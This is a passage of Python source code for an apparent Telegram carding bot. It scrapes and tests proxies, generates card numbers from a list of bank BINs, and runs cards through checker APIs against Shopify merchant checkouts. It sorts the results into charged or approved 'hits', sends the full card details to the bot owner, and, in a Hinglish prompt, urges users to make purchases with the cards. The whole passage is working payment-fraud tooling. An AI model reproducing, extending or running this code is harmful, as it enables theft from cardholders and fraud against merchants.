        url = f"{scheme}://{host}:{port_num}"

    return {
        "raw": p,
        "scheme": scheme,
        "host": host,
        "port": port_num,
        "user": user,
        "pwd": pwd,
        "url": url,
    }


def _normalize_proxy_url(proxy_str: str) -> str | None:
    parsed = parse_proxy_entry(proxy_str)
    return parsed["url"] if parsed else None


def extract_proxies_from_text(content: str) -> list[str]:
    if not content:
        return []
    found = []
    seen = set()
    s_strip = content.strip()
    if s_strip.startswith(("[", "{")):
        try:
            obj = json.loads(s_strip)
            items = obj if isinstance(obj, list) else (obj.get("proxies") if isinstance(obj, dict) else [])
            if isinstance(items, list):
                for it in items:
                    cand = str(it.get("proxy") if isinstance(it, dict) else it).strip()
                    if parse_proxy_entry(cand) and cand not in seen:
                        seen.add(cand)
                        found.append(cand)
                if found:
                    return found
        except Exception:
            pass

    for line in content.splitlines():
        for token in re.split(r"[\s,;]+", line.strip()):
            tok = token.strip()
            if not tok:
                continue
            if parse_proxy_entry(tok) and tok not in seen:
                seen.add(tok)
                found.append(tok)
    return found


async def fetch_and_save_proxyscrape_proxies(url: str = PROXYSCRAPE_URL, max_count: int = 200) -> tuple[bool, int, str]:
    target_url = (url or PROXYSCRAPE_URL).strip()
    try:
        timeout = aiohttp.ClientTimeout(total=20, connect=10)
        headers = {"User-Agent": "Mozilla/5.0"}
        async with aiohttp.ClientSession(timeout=timeout, headers=headers) as sess:
            async with sess.get(target_url) as resp:
                if resp.status != 200:
                    err = f"ProxyScrape HTTP {resp.status}"
                    await notify_owner_alert("PROXYSCRAPE ERROR", err)
                    return False, 0, err
                body = await resp.text(errors="ignore")
    except Exception as e:
        err = f"ProxyScrape fetch failed: {str(e)[:120]}"
        await notify_owner_alert("PROXYSCRAPE ERROR", err)
        return False, 0, err

    parsed_list = extract_proxies_from_text(body)
    if not parsed_list:
        for line in body.splitlines():
            p = line.strip()
            if p and ":" in p:
                parsed_list.append(p)

    unique_proxies = list(dict.fromkeys(p.strip() for p in parsed_list if p.strip()))
    if max_count and len(unique_proxies) > max_count:
        unique_proxies = unique_proxies[:max_count]

    if not unique_proxies:
        err = "ProxyScrape se 0 valid proxies aayi."
        await notify_owner_alert("NO PROXIES", err)
        return False, 0, err

    async with aiofiles.open(PROXY_FILE, "w", encoding="utf-8") as f:
        for p in unique_proxies:
            await f.write(f"{p}\n")

    return True, len(unique_proxies), f"Loaded {len(unique_proxies)} proxies from ProxyScrape"


def load_proxies():
    if not os.path.exists(PROXY_FILE):
        return []
    try:
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
            return [line.strip() for line in f if line.strip() and not line.strip().startswith("#")]
    except Exception as e:
        print(f"Error reading {PROXY_FILE}: {e}")
        return get_file_lines(PROXY_FILE)


async def load_user_sites():
    if not os.path.exists(USER_SITES_FILE):
        return {}
    try:
        async with aiofiles.open(USER_SITES_FILE, "r", encoding="utf-8") as f:
            content = await f.read()
        return json.loads(content)
    except Exception:
        return {}


async def save_user_sites(data):
    async with aiofiles.open(USER_SITES_FILE, "w", encoding="utf-8") as f:
        await f.write(json.dumps(data, indent=4))


def get_user_sites_sync(user_id):
    if not os.path.exists(USER_SITES_FILE):
        return []
    try:
        with open(USER_SITES_FILE, "r", encoding="utf-8") as f:
            data = json.load(f)
        return data.get(str(user_id), [])
    except Exception:
        return []


async def add_user_site(user_id, site):
    data = await load_user_sites()
    user_sites = data.get(str(user_id), [])
    if site not in user_sites:
        user_sites.append(site)
        data[str(user_id)] = user_sites
        await save_user_sites(data)
        return True
    return False


async def remove_user_site(user_id, site):
    data = await load_user_sites()
    user_sites = data.get(str(user_id), [])
    if site in user_sites:
        user_sites.remove(site)
        if user_sites:
            data[str(user_id)] = user_sites
        else:
            data.pop(str(user_id), None)
        await save_user_sites(data)
        return True
    return False


async def clear_user_sites(user_id):
    data = await load_user_sites()
    if str(user_id) in data:
        del data[str(user_id)]
        await save_user_sites(data)
        return True
    return False


def get_checker_sites(user_id):
    user_sites = get_user_sites_sync(user_id)
    if user_sites:
        return user_sites
    return load_sites()


def extract_cc(text):
    pattern = r"(\d{15,16})\|(\d{2})\|(\d{2,4})\|(\d{3,4})"
    matches = re.findall(pattern, text)
    cards = []
    for card, month, year, cvv in matches:
        if len(year) == 2:
            year = "20" + year
        cards.append(f"{card}|{month}|{year}|{cvv}")
    return cards


def generate_cc(bin_prefix, count=10):
    cards = []
    for _ in range(count):
        remaining = 16 - len(bin_prefix)
        card_num = bin_prefix + "".join(str(random.randint(0, 9)) for _ in range(remaining))
        month = random.randint(1, 12)
        year = random.randint(2026, 2030)
        cvv = random.randint(100, 999)
        cards.append(f"{card_num[:16]}|{month:02d}|{year}|{cvv}")
    return cards


def generate_fake_cc():
    bins = [
        "414720", "400022", "424631", "443044", "438787", "456598",
        "423698", "414740", "481169", "539295", "402018", "434258",
        "478200", "520711", "426684", "400167", "446540", "459360",
        "531278", "515678", "424721", "438854", "481582", "552492",
        "464018", "427088", "514616", "438857", "481583", "474488"
    ]
    bin_prefix = random.choice(bins)
    remaining = 16 - len(bin_prefix)
    card_num = bin_prefix + "".join(str(random.randint(0, 9)) for _ in range(remaining))
    month = random.randint(1, 12)
    year = random.randint(2027, 2030)
    cvv = random.randint(100, 999)
    return f"{card_num[:16]}|{month:02d}|{year}|{cvv}"


async def get_bin_info(card_number):
    try:
        bin_number = card_number[:6]
        timeout = aiohttp.ClientTimeout(total=15)
        async with aiohttp.ClientSession(timeout=timeout) as session:
            async with session.get(f"https://bins.antipublic.cc/bins/{bin_number}") as res:
                if res.status != 200:
                    return "BIN Info Not Found", "-", "-", "-", "-", ""
                data = await res.json(content_type=None)
                return (
                    data.get("brand", "-"),
                    data.get("type", "-"),
                    data.get("level", "-"),
                    data.get("bank", "-"),
                    data.get("country_name", "-"),
                    data.get("country_flag", "")
                )
    except Exception:
        return "-", "-", "-", "-", "-", ""


def generate_key(days: int) -> str:
    return f"{secrets.token_hex(16).upper()}-{int(days)}D"


def redeem_key(key: str, user_id: int) -> str:
    key = (key or "").strip().upper()
    if not key:
        return "invalid"

    issued = {k.upper() for k in get_file_lines(KEYS_FILE)}
    if key not in issued:
        return "invalid"

    used = set()
    if os.path.exists(USED_KEYS_FILE):
        for line in get_file_lines(USED_KEYS_FILE):
            used.add(line.split("|", 1)[0].strip().upper())
    if key in used:
        return "used"

    m = re.match(r"^([0-9A-F]+)-(\d+)D$", key)
    if not m:
        return "invalid"
    try:
        days = int(m.group(2))
        if days < 1 or days > 3650:
            return "invalid"
    except Exception:
        return "invalid"

    if is_premium(user_id):
        return "already_premium"

    expiry = (datetime.now() + timedelta(days=days)).strftime("%Y-%m-%d %H:%M:%S")
    with open(PREMIUM_FILE, "a", encoding="utf-8") as f:
        f.write(f"{user_id}|{expiry}\n")

    with open(USED_KEYS_FILE, "a", encoding="utf-8") as f:
        f.write(f"{key}|{user_id}|{datetime.now().isoformat()}\n")

    return "success"


_DEAD_INDICATORS = (
    "receipt id is empty", "handle is empty", "product id is empty",
    "tax amount is empty", "payment method identifier is empty",
    "invalid url", "error in 1st req", "error in 1 req",
    "cloudflare", "connection failed", "timed out",
    "access denied", "tlsv1 alert", "ssl routines",
    "could not resolve", "domain name not found",
    "name or service not known", "openssl ssl_connect",
    "empty reply from server", "httperror504", "http error",
    "timeout", "unreachable", "ssl error",
    "502", "503", "504", "bad gateway", "service unavailable",
    "gateway timeout", "network error", "connection reset",
    "failed to detect product", "failed to create checkout",
    "failed to tokenize card", "failed to get proposal data",
    "submit rejected", "handle error", "http 404",
    "delivery_delivery_line_detail_changed", "delivery_address2_required",
    "url rejected", "malformed input", "amount_too_small", "amount too small",
    "site dead", "captcha_required", "captcha required", "site errors", "failed",
    "all products sold out", "no_session_token", "tokenize_fail",
    "merchandise_expected_price_mismatch", "payments_credit_card_generic",
    "payments_payment_flexibility_terms_id_mismatch",
    "failed to get session token", "no valid payment method found",
    "unable to get payment token", "cart failed with status 503",
    "invalid json response", "expecting value", "site not supported",
    "no valid products", "no_products", "no products", "product not found",
    "sold_out", "sold out", "product price too high", "site requires login",
    "proxy error", "status: 4", "error processing card",
    "generic_error", "429", "rate limit", "too many requests"
)


def is_dead_site_error(msg):
    if not msg:
        return True
    msg_lower = str(msg).lower()
    return any(x in msg_lower for x in _DEAD_INDICATORS)


def _extract_price_from_payload(payload: dict) -> str:
    if not isinstance(payload, dict):
        return "-"
    candidate_keys = (
        "Price", "price", "Amount", "amount", "Total", "total",
        "PriceAmount", "price_amount", "CheckoutPrice", "checkout_price",
        "TotalAmount", "total_amount", "Subtotal", "subtotal", "Value", "value"
    )
    containers = [payload]
    for ck in ("data", "result", "checkout", "payment", "quote", "order", "cart"):
        sub = payload.get(ck)
        if isinstance(sub, dict):
            containers.append(sub)

    for cont in containers:
        for k in candidate_keys:
            val = cont.get(k)
            if val is None:
                continue
            if isinstance(val, (int, float)):
                if float(val) > 0:
                    return f"{float(val):.2f}" if "." in str(val) or float(val) % 1 != 0 else str(int(val))
            elif isinstance(val, dict):
                for sub_k in ("amount", "value", "price", "total", "formatted"):
                    sv = val.get(sub_k)
                    if sv is not None and str(sv).strip() not in ("", "-", "?", "none", "null", "n/a", "na"):
                        return str(sv).strip()
            else:
                s = str(val).strip()
                if s and s.lower() not in ("-", "?", "none", "null", "n/a", "na", "undefined"):
                    m = re.search(r"(\d+(?:\.\d+)?)", s.replace(",", ""))
                    if m:
                        num_str = m.group(1)
                        curr_m = re.search(r"\b([A-Za-z]{3})\b", s)
                        if curr_m:
                            return f"{num_str} {curr_m.group(1).upper()}"
                        return num_str
                    return s
    return "-"


def _format_gate_price_line(price_val, gate_label: str = "SHOPIFY PAYMENTS") -> str:
    raw_p = str(price_val or "").strip()
    if not raw_p or raw_p.lower() in ("-", "?", "none", "null", "n/a", "na", "undefined"):
        return f"{gate_label} $0.00 USD"
    m = re.search(r"(\d+(?:\.\d+)?)", raw_p.replace(",", ""))
    if not m:
        return f"{gate_label} $0.00 USD"
    amt_str = m.group(1)
    curr_m = re.search(r"\b([A-Za-z]{3})\b", raw_p)
    curr = curr_m.group(1).upper() if curr_m else "USD"
    return f"{gate_label} ${amt_str} {curr}"


async def _check_socks_tcp_handshake(host: str, port: int, version: int = 5, user: str = "", pwd: str = "", timeout_sec: float = 8.0) -> bool:
    try:
        reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout=timeout_sec)
        try:
            if version == 4:
                ip_bytes = bytes(map(int, "1.1.1.1".split(".")))
                req = b"\x04\x01" + port.to_bytes(2, "big") + ip_bytes + (user.encode() if user else b"") + b"\x00"
                writer.write(req)
                await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                resp = await asyncio.wait_for(reader.readexactly(8), timeout=timeout_sec)
                return len(resp) >= 2 and resp[1] == 0x5A
            else:
                if user:
                    writer.write(b"\x05\x02\x00\x02")
                else:
                    writer.write(b"\x05\x01\x00")
                await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                greet = await asyncio.wait_for(reader.readexactly(2), timeout=timeout_sec)
                if len(greet) < 2 or greet[0] != 0x05:
                    return False
                if greet[1] == 0x02:
                    if not user:
                        return False
                    auth_pkt = b"\x01" + bytes([len(user)]) + user.encode() + bytes([len(pwd)]) + pwd.encode()
                    writer.write(auth_pkt)
                    await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                    auth_resp = await asyncio.wait_for(reader.readexactly(2), timeout=timeout_sec)
                    if len(auth_resp) < 2 or auth_resp[1] != 0x00:
                        return False
                elif greet[1] != 0x00:
                    return False
                conn_pkt = b"\x05\x01\x00\x01" + bytes(map(int, "1.1.1.1".split("."))) + (80).to_bytes(2, "big")
                writer.write(conn_pkt)
                await asyncio.wait_for(writer.drain(), timeout=timeout_sec)
                conn_resp = await asyncio.wait_for(reader.readexactly(4), timeout=timeout_sec)
                return len(conn_resp) >= 2 and conn_resp[0] == 0x05 and conn_resp[1] == 0x00
        finally:
            try:
                writer.close()
                await writer.wait_closed()
            except Exception:
                pass
    except Exception:
        return False


async def test_proxy(proxy, session=None):
    raw_proxy = (proxy or "").strip()
    proxy_url = _normalize_proxy_url(raw_proxy)
    if not proxy_url:
        return {"proxy": raw_proxy, "status": "dead", "ms": 0}

    t0 = time.monotonic()
    probe_urls = [
        "http://httpbin.org/ip",
        "http://ip-api.com/json/?fields=status,countryCode",
        "https://api.ipify.org?format=json",
    ]

    if proxy_url.lower().startswith(("http://", "https://")):
        timeout = aiohttp.ClientTimeout(total=10, connect=6)
        for p_url in probe_urls:
            try:
                async with aiohttp.ClientSession(timeout=timeout) as p_sess:
                    async with p_sess.get(p_url, proxy=proxy_url, ssl=False) as resp:
                        if resp.status in (200, 204, 403):
                            ms = int((time.monotonic() - t0) * 1000)
                            return {"proxy": raw_proxy, "status": "alive", "ms": ms}
            except Exception:
                continue

    if proxy_url.lower().startswith(("socks4://", "socks5://")):
        try:
            from aiohttp_socks import ProxyConnector
            connector = ProxyConnector.from_url(proxy_url, rdns=True)
            timeout = aiohttp.ClientTimeout(total=10, connect=6)
            async with aiohttp.ClientSession(connector=connector, timeout=timeout) as s_sess:
                async with s_sess.get("http://httpbin.org/ip") as resp:
                    if resp.status in (200, 204, 403):
                        ms = int((time.monotonic() - t0) * 1000)
                        return {"proxy": raw_proxy, "status": "alive", "ms": ms}
        except ImportError:
            try:
                parsed_s = parse_proxy_entry(raw_proxy)
                if parsed_s and parsed_s["scheme"] in ("socks4", "socks5"):
                    scheme, u, p, h, pt = parsed_s["scheme"], parsed_s["user"], parsed_s["pwd"], parsed_s["host"], parsed_s["port"]
                    ok = await _check_socks_tcp_handshake(h, pt, version=(4 if scheme == "socks4" else 5), user=u, pwd=p, timeout_sec=7.0)
                    if ok:
                        ms = int((time.monotonic() - t0) * 1000)
                        return {"proxy": raw_proxy, "status": "alive", "ms": ms}
            except Exception:
                pass
        except Exception:
            pass

    return {"proxy": raw_proxy, "status": "dead", "ms": 0}


async def check_one_site(session, site, proxies=None):
    try:
        if not site.startswith("http"):
            site = "https://" + site
        async with session.get(site, allow_redirects=True, timeout=aiohttp.ClientTimeout(total=10)) as resp:
            if resp.status >= 500 or resp.status == 404:
                return site, False
        if proxies:
            proxy = random.choice(proxies)
            test_card = "5154623245618097|03|2032|156"
            api_url = (pick_shopify_api() or SHOPIFY_APIS[0]).rstrip("?")
            url = f"{api_url}?site={site}&cc={test_card}&proxy={proxy}"
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=20)) as api_resp:
                raw = await api_resp.json(content_type=None)
            response_msg = str(raw.get("Response", "")).lower()
            if is_dead_site_error(response_msg):
                return site, False
        return site, True
    except Exception:
        return site, False


async def fast_site_check(sites, proxies=None):
    timeout = aiohttp.ClientTimeout(total=22)
    connector = aiohttp.TCPConnector(limit=25, ssl=False)
    async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
        results = await asyncio.gather(*[check_one_site(session, site, proxies=proxies) for site in sites])
    alive = [site for site, ok in results if ok]
    dead = len(results) - len(alive)
    return alive, dead


async def check_card(card, site, proxy, session=None):
    global API_FAIL_COUNT
    try:
        parts = card.split("|")
        if len(parts) != 4:
            return {
                "status": "Site Error",
                "message": "Invalid card format",
                "card": card,
                "site": site,
                "gateway": "Auto Shopify",
                "price": "-",
                "retry": False
            }

        if not site.startswith("http"):
            site = f"https://{site}"

        tried_apis = set()
        last_exc = None
        raw = None

        for _ in range(max(1, len(SHOPIFY_APIS) + 1)):
            api_url = pick_shopify_api(exclude=tried_apis)
            if not api_url:
                break
            api_url = api_url.rstrip("?")
            tried_apis.add(api_url)

            proxy_part = f"&proxy={proxy}" if proxy else ""
            url = f"{api_url}?site={site}&cc={card}{proxy_part}"
            timeout = aiohttp.ClientTimeout(total=30)
            t0 = time.monotonic()

            try:
                if session is not None:
                    async with session.get(url, timeout=timeout) as resp:
                        if resp.status >= 500 or resp.status in (402, 403, 429):
                            record_api_result(api_url, False, (time.monotonic() - t0) * 1000)
                            last_exc = RuntimeError(f"API HTTP {resp.status}")
                            continue
                        text_body = await resp.text()
                else:
                    async with aiohttp.ClientSession(timeout=timeout) as temp_session:
                        async with temp_session.get(url) as resp:
                            if resp.status >= 500 or resp.status in (402, 403, 429):
                                record_api_result(api_url, False, (time.monotonic() - t0) * 1000)
                                last_exc = RuntimeError(f"API HTTP {resp.status}")
                                continue
                            text_body = await resp.text()

                ms = (time.monotonic() - t0) * 1000
                try:
                    raw = json.loads(text_body)
                except Exception:
                    raw = None

                if not isinstance(raw, dict):
                    record_api_result(api_url, False, ms)
                    last_exc = RuntimeError(f"Non-JSON response: {text_body[:60]}")
                    continue

                record_api_result(api_url, True, ms)
                break
            except Exception as exc:
                record_api_result(api_url, False, (time.monotonic() - t0) * 1000)
                last_exc = exc
                continue

        if not isinstance(raw, dict):
            async with API_FAIL_LOCK:
                API_FAIL_COUNT += 1
            err_detail = str(last_exc)[:80] if last_exc else "All API nodes failed"
            return {
                "status": "Site Error",
                "message": f"API Error ({err_detail})",
                "card": card,
                "retry": True,
                "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮",
                "price": "-",
                "site": site
            }

        raw_err = raw.get("error", "")
        if isinstance(raw_err, dict):
            raw_err = raw_err.get("message") or raw_err.get("code") or "Error"
        response_msg = str(raw.get("Response") or raw.get("message") or raw_err or "").strip()
        if response_msg.lower() in ("error", "error:"):
            response_msg = "Gateway Error"
        price = _extract_price_from_payload(raw)
        raw_gate = raw.get("Gateway", raw.get("Gate", raw.get("gateway", "")))
        gate = str(raw_gate).strip() if str(raw_gate or "").strip() and str(raw_gate).strip().lower() != "unknown" else "SHOPIFY PAYMENTS"
        status_raw = raw.get("Status", raw.get("status", ""))
        status_str = str(status_raw).strip()
        response_lower = response_msg.lower()

        hard_site_err = (
            "invalid url", "error in 1st req", "error in 1 req",
            "cloudflare", "connection failed", "timed out",
            "access denied", "tlsv1 alert", "ssl routines",
            "could not resolve", "domain name not found",
            "name or service not known", "openssl ssl_connect",
            "empty reply from server", "httperror504",
            "timeout", "unreachable", "ssl error",
            "bad gateway", "service unavailable", "gateway timeout",
            "network error", "connection reset",
            "failed to detect product", "failed to create checkout",
            "failed to tokenize card", "failed to get proposal data",
            "submit rejected", "handle error", "http 404",
            "url rejected", "malformed input", "site dead",
            "captcha_required", "captcha required", "site errors",
            "all products sold out", "no_session_token", "tokenize_fail",
            "failed to get session token", "no valid payment method found",
            "unable to get payment token", "invalid json response",
            "site not supported", "no valid products", "site requires login",
            "proxy error", "402", "payment required", "error processing card",
            "rate limit", "too many requests"
        )
        if any(x in response_lower for x in hard_site_err):
            async with API_FAIL_LOCK:
                API_FAIL_COUNT += 1
            return {
                "status": "Site Error",
                "message": response_msg[:150] if response_msg else "Site Error",
                "card": card,
                "retry": True,
                "gateway": gate,
                "price": price,
                "site": site
            }

        async with API_FAIL_LOCK:
            if API_FAIL_COUNT > 0:
                API_FAIL_COUNT = 0

        charged_triggers = (
            "charged", "order completed", "order_placed", "order_paid",
            "insufficient_funds", "insufficient funds", "thank you", "payment successful", "💎"
        )
        if status_str.lower() == "charged" or any(x in response_lower for x in charged_triggers):
            return {
                "status": "Charged",
                "raw_status": status_str,
                "message": response_msg[:150] if response_msg else "Charged",
                "card": card,
                "site": site,
                "gateway": gate,
                "price": price,
                "retry": False
            }

        approved_triggers = (
            "otp_required", "otp required", "approved", "live",
            "invalid_cvv", "incorrect_cvv", "invalid_cvc", "incorrect_cvc",
            "invalid cvv", "incorrect cvv", "invalid cvc", "incorrect cvc",
            "incorrect_zip", "incorrect zip", "cvv mismatch", "avs mismatch"
        )
        if status_str.lower() in ("approved", "live") or any(x in response_lower for x in approved_triggers):
            return {
                "status": "Approved",
                "raw_status": status_str,
                "message": response_msg[:150] if response_msg else "Approved",
                "card": card,
                "site": site,
                "gateway": gate,
                "price": price,
                "retry": False
            }

        return {
            "status": "Dead",
            "message": (response_msg[:150] if response_msg else "CARD_DECLINED"),
            "card": card,
            "site": site,
            "gateway": gate,
            "price": price,
            "retry": False
        }

    except asyncio.TimeoutError:
        async with API_FAIL_LOCK:
            API_FAIL_COUNT += 1
        return {
            "status": "Site Error",
            "message": "Request timeout",
            "card": card,
            "retry": True,
            "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮",
            "price": "-",
            "site": site
        }
    except Exception as e:
        async with API_FAIL_LOCK:
            API_FAIL_COUNT += 1
        return {
            "status": "Site Error",
            "message": f"Error: {str(e)[:80]}",
            "card": card,
            "retry": True,
            "gateway": "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮",
            "price": "-",
            "site": site
        }


async def check_card_with_retry(card, sites, proxies, max_retries=12, session=None):
    if not sites:
        return {"status": "Dead", "message": "No sites available", "card": card, "gateway": "-", "price": "-", "site": None, "retry": False}

    site_pool = list(dict.fromkeys(s.strip() for s in sites if s and s.strip()))
    if not site_pool:
        site_pool = list(sites)
    random.shuffle(site_pool)

    proxy_pool = list(dict.fromkeys(p.strip() for p in proxies if p and p.strip())) if proxies else [None]
    if not proxy_pool:
        proxy_pool = [None]
    random.shuffle(proxy_pool)

    last_error = "Declined"
    last_site = None
    last_price = "-"
    last_gate = "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮"

    for attempt in range(max_retries):
        site = site_pool[attempt % len(site_pool)]
        proxy = proxy_pool[attempt % len(proxy_pool)]
        result = await check_card(card, site, proxy, session=session)
        result["site"] = site
        last_site = site
        last_price = result.get("price", "-")
        last_gate = result.get("gateway", "𝘼𝙪𝙩𝙤 𝙎𝙝𝙤𝙥𝙞𝙛𝙮")

        if not result.get("retry"):
            return result

        last_error = result.get("message", "Declined")
        if attempt < max_retries - 1:
            await asyncio.sleep(0.2)

    clean_reason = str(last_error).replace("Site/API Error", "Declined").strip()
    if not clean_reason or clean_reason.lower() in ("error", "error:"):
        clean_reason = "Declined"
    return {
        "status": "Dead",
        "message": clean_reason[:120],
        "card": card,
        "gateway": last_gate,
        "price": last_price,
        "site": last_site,
        "retry": False
    }


FB_PROMPT_TEXT = "aba lode dekh kya raha hai hit maar card aya naa ab ja jake hit pel kisi website per kuch purchase maar or screenshot of hit as feedback bot main de /fb use kr k"


def _stylized_hit_status(status: str) -> str:
    st_low = str(status or "").strip().lower()
    if "charg" in st_low:
        return "𝗖𝗛𝗔𝗥𝗚𝗘𝗗 💎"
    if "approv" in st_low or "live" in st_low:
        return "𝗔𝗣𝗣𝗥𝗢𝗩𝗘𝗗 ✅"
    if "declin" in st_low or "dead" in st_low or "error" in st_low:
        return "𝗗𝗘𝗖𝗟𝗜𝗡𝗘𝗗 ❌"
    return f"{status.upper()} 🔥"


def _format_short_raw_two_lines(raw_text: str, max_len: int = 38) -> str:
    cleaned = re.sub(r"\s+", " ", str(raw_text or "UNKNOWN").replace("_", " ")).strip()
    if len(cleaned) <= max_len:
        return f"<code>{cleaned}</code>"
    split_at = cleaned.rfind(" ", 0, max_len)
    if split_at <= 8:
        split_at = max_len
    line1 = cleaned[:split_at].strip()
    line2 = cleaned[split_at:].strip()
    if len(line2) > max_len:
        line2 = line2[:max_len - 1].rstrip() + "…"
    return f"<code>{line1}</code>\n  <code>{line2}</code>"


def _role_tag_for_user(user_id: int) -> str:
    if _is_strict_owner(user_id):
        return "👑 [OWNER]"
    if _is_any_admin(user_id):
        return "👑 [ADMIN]"
    if is_premium(user_id):
        return "💎 [PREMIUM]"
    return "⭐ [FREE]"


def _mask_card_details(card_full: str) -> str:
    raw = str(card_full or "").strip()
    parts = [p.strip() for p in raw.split("|")]
    num = parts[0] if parts else raw
    if len(num) >= 10:
        masked_num = f"{num[:6]}{'*' * (len(num) - 10)}{num[-4:]}"
    elif len(num) >= 6:
        masked_num = f"{num[:4]}****"
    else:
        masked_num = "****"
    if len(parts) >= 4:
        return f"{masked_num}|XX|XXXX|XXX"
    return masked_num


async def _format_hit_card(user_id, result, status, name, elapsed_sec=None, mask_card: bool = False):
    card_full = str(result.get("card", "") or "").strip()
    card_num = card_full.split("|")[0] if "|" in card_full else card_full
    display_card = _mask_card_details(card_full) if mask_card else card_full
    raw_block = _format_short_raw_two_lines(result.get("message", "") or "UNKNOWN", max_len=38)
    gate_label = str(result.get("gateway") or "SHOPIFY PAYMENTS").strip().upper()
    if gate_label in ("AUTO SHOPIFY", "𝘼𝙐𝙏𝙊 𝙎𝙃𝙊𝙋𝙄𝙁𝙔", "SHOPIFY"):
        gate_label = "SHOPIFY PAYMENTS"
    price_val = result.get("price", "-")
    if not price_val or str(price_val).strip().lower() in ("-", "?", "none", "null", "n/a", "na"):
        price_val = _extract_price_from_payload(result if isinstance(result, dict) else {})
    amt_line = _format_gate_price_line(price_val, gate_label=gate_label)

    brand, bin_type, level, bank, country, flag = await get_bin_info(card_num)
    type_label = f"[ {str(bin_type or 'CARD').upper()} ]"
    bank_str = str(bank or "UNKNOWN BANK").upper()
    country_str = f"{flag} {str(country or '').upper()}".strip() if (country or flag) else "UNKNOWN"
    info_line = f"{str(brand or 'CARD').upper()} - {bank_str} - {country_str}"

    t_taken = f"{float(elapsed_sec):.2f}s" if elapsed_sec is not None else f"{random.uniform(5.0, 25.0):.2f}s"
    st_stylized = _stylized_hit_status(status)
    role_badge = _role_tag_for_user(user_id)
    safe_name = str(name or "User").replace("<", "&lt;").replace(">", "&gt;")

    return (
        f"[⌭] Sᴛᴀᴛᴜs ➵ {st_stylized}\n"
        f"💳\n"
        f"⤷ <code>{display_card}</code>\n"
        f"━━━━━━━━━━━\n"
        f"⬢ Gᴀᴛᴇ ➵ <code>{amt_line}</code>\n"
        f"⬡ Rᴀᴡ ➵ {raw_block}\n"
        f"━━━━━━━━━━━\n"
        f"Tʏᴘᴇ ➵ <code>{type_label}</code>\n"
        f"Iɴꜰᴏ ➵ <code>{info_line}</code>\n"
        f"━━━━━━━━━━━\n"
        f"🔜 ➵ <code>{t_taken}</code>\n"
        f"👤 ➵ <a href=\"tg://user?id={user_id}\">{safe_name}</a> {role_badge}\n"
        f"🏴‍☠️ ➵ <a href=\"tg://user?id={OWNER_ID}\">{OWNER_NAME}</a> 🏆"
    )


def _parse_usd_amount(price_val) -> float | None:
    if price_val is None:
        return None
    s = str(price_val).strip()
    if not s or s == "-":
        return None
    m = re.search(r"(\d+(?:\.\d+)?)", s.replace(",", ""))
    if not m:
        return None
    try:
        return float(m.group(1))
    except Exception:
        return None


async def send_realtime_hit_dm(user_id, result, status, name, elapsed_sec=None):
    if result.get("status") not in ("Charged", "Approved"):
        return
    try:
        msg = await _format_hit_card(user_id, result, status, name, elapsed_sec=elapsed_sec, mask_card=False)
        if not _is_strict_owner(user_id):
            msg = f"{msg}\n━━━━━━━━━━━━━━━━━━━\n<code>{FB_PROMPT_TEXT}</code>"
        await bot.send_message(user_id, premium_emoji(msg), parse_mode="html")
    except Exception as e:
        print(f"hit dm error: {e}")


async def _send_hit_to_dest(dest_id, html_msg: str):
    try:
        entity = await _resolve_target_entity(dest_id)
    except Exception:
        entity = dest_id
    try:
        await bot.send_message(entity, premium_emoji(html_msg), parse_mode="html")
        return True
    except FloodWaitError as e:
        await asyncio.sleep(e.seconds)
        try:
            await bot.send_message(entity, premium_emoji(html_msg), parse_mode="html")
            return True
        except Exception:
            return False
    except Exception:
        return False


async def send_realtime_hit_group(user_id, result, status, name, elapsed_sec=None):
    status_norm = str(result.get("status") or status or "").strip()
    if status_norm not in ("Charged", "Approved"):
        return
    try:
        sync_channel_runtime()
        amt = _parse_usd_amount(result.get("price"))
        is_owner_under_5 = bool(_is_strict_owner(user_id) and amt is not None and amt < 5.0)
        masked_msg = await _format_hit_card(user_id, result, status_norm, name, elapsed_sec=elapsed_sec, mask_card=True)

        extra_dest = -1005903290297
        if is_owner_under_5:
            await _send_hit_to_dest(OWNER_UNDER5_CHAT_ID, masked_msg)
        else:
            ok = await _send_hit_to_dest(MAIN_CHANNEL_ID, masked_msg)
            if not ok and MAIN_CHANNEL_ID != HIT_GROUP_TARGET:
                await _send_hit_to_dest(HIT_GROUP_TARGET, masked_msg)
        if extra_dest not in (MAIN_CHANNEL_ID, HIT_GROUP_TARGET):
            await _send_hit_to_dest(extra_dest, masked_msg)

        unmasked_owner_msg = await _format_hit_card(user_id, result, status_norm, name, elapsed_sec=elapsed_sec, mask_card=False)
        raw_cc = str(result.get("card", "") or "").strip()
        owner_buttons = [[Button.inline("𝘾𝙊𝙋𝙔 𝘾𝘾", f"copycc_{raw_cc}".encode())]] if raw_cc else None
        await bot.send_message(int(OWNER_ID), premium_emoji(unmasked_owner_msg), buttons=owner_buttons, parse_mode="html")
    except Exception as e:
        print(f"send_realtime_hit_group error: {e}")


async def update_progress(chat_id, message_id, results, current_attempt_count, first_name="User", session_key=""):
    current_time = get_indian_time()
    charged = len(results.get("charged", []))
    approved = len(results.get("approved", []))
    dead = len(results.get("dead", []))
    errors = len(results.get("error_cards", []))
    total = results.get("total", 0)

    pct = int((current_attempt_count / total) * 10) if total > 0 else 0
    pct = min(max(pct, 0), 10)
    bar = "🟩" * pct + "⬜" * (10 - pct)

    is_paused = bool(active_sessions.get(session_key, {}).get("paused") is True or is_global_paused())
    status_label = "𝗣𝗔𝗨𝗦𝗘𝗗 ⏸️" if is_paused else "𝗖𝗛𝗘𝗖𝗞𝗜𝗡𝗚..."
    toggle_btn = (
        Button.inline("▶️ 𝗥𝗲𝘀𝘂𝗺𝗲", f"resume_{session_key}".encode())
        if is_paused
        else Button.inline("⏸️ 𝗣𝗮𝘂𝘀𝗲", f"pause_{session_key}".encode())
    )

    pct_num = int((current_attempt_count / total) * 100) if total > 0 else 0
    text = f"""<b>╭──────────────────────────╮</b>
